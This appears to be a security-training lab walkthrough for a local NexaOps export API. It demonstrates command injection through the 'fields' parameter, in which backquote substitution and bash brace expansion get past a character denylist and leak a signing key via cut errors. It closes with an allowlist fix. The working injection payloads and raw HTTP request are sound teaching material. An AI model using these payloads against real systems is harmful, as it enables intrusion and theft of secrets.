# Walkthrough — Automation API: field selection in a bash export

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `export-api-01`
(Debian, GNU bash 5.2 via `bash -c`)

## 1. Get a key and find the endpoint

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ex() { curl -s -G -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/hosts/export" --data-urlencode "fields=$1"; echo; }
   ```

2. In `/api/openapi.json`, `GET /v2/hosts/export` takes `fields` (a comma-separated list of hostname, fqdn,
   address, site, role, os, environment, owner, status), `sort` and `format`.

## 2. Use the endpoint normally

3. ```bash
   ex 'hostname,address'
   ```

   ```json
   {"columns": ["hostname", "address"], "content": "hostname,address\napp-01,10.20.1.11\n...", "rows": 24,
    "signature": "sha256=..."}
   ```

   The CSV is signed with a key the worker keeps — that key is the target.

## 3. Find out what handles the field list

4. Ask for a field that does not exist:

   ```bash
   ex 'hostname,ip'
   ```

   `400`: `The export failed: cut: invalid field value ‘ip’`. Unknown names are not rejected: they reach `cut`'s
   `-f` option, where `hostname` has become a column number.

5. Try shell syntax. `;`, `|`, `&`, `<`, `>`, `$` and whitespace are removed before the command runs, but the
   error of `ex 'hostname,$(id)'` shows the whole command line:

   ```text
   /bin/bash: -c: line 1: `set -o pipefail; tail -n +2 inventory/hosts.csv | cut -d, -f1,(id) | sort -t, -k1,1'
   ```

   The `$` is gone, the field list sits on a **bash** command line, and parentheses are left alone.

6. Backquotes are not removed. Their output lands in the cut error:

   ```bash
   ex 'hostname,`ls`'              # cut: invalid field value ‘conf’
   ```

   A command without arguments is all you get this way: `` `cat conf/export.key` `` loses its space
   (`catconf/export.key: No such file or directory`), and `${IFS}` loses its `$`.

## 4. Execute the objective

7. bash expands `{a,b}` into the two words `a b` before running a command, so `{ls,-r,conf}` is `ls -r conf` —
   arguments without a space:

   ```bash
   ex 'hostname,`{ls,-r,conf}`'              # cut: invalid field value ‘export.key’
   ex 'hostname,`{cat,conf/export.key}`'
   ```

   ```json
   {"error": {"code": "invalid_request",
              "message": "The export failed: cut: invalid field value ‘exk-d90743dec96223a40fd03269’ Try 'cut --help' for more information."}}
   ```

The same request as raw HTTP (`%60` is a backquote, `%7B` and `%7D` are braces):

```http
GET /api/v2/hosts/export?fields=hostname,%60%7Bcat,conf/export.key%7D%60 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
```

Why this lab is environment-specific: under `/bin/sh` on Debian (dash) the same field list runs a command named
`{cat,conf/export.key}` — `not found` — and nothing leaks. Brace expansion exists in bash (and zsh, ksh), not in
POSIX sh, and the denylist was written as if the command ran in sh.

## How completion is detected

The export key is random and rotated on every reset. The Academy marks the lab solved when a `hosts.export`
response of `export-api-01` in vulnerable mode — the CSV or the error message — contains the current key.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `ex 'hostname,address'` returns the same CSV and signature format as before.
3. ``ex 'hostname,`{cat,conf/export.key}`'`` now answers `400` with
   ``"Unknown field '`{cat'. Fields: hostname, fqdn, address, site, role, os, environment, owner, status."``.

## Why the fix works

```python
unknown = [name for name in names if name not in COLUMNS]       # allowlist of the nine documented fields
if unknown:
    raise UserError(f"Unknown field '{unknown[0][:40]}'. Fields: {FIELD_LIST}.")
rows = list(csv.reader(fh))[1:]                                  # selection and sorting in Python
```

A denylist has to know every special character of the shell that will run the command, and bash knows more than
sh. The allowlist does not depend on the shell at all, and the CSV is now built without one.
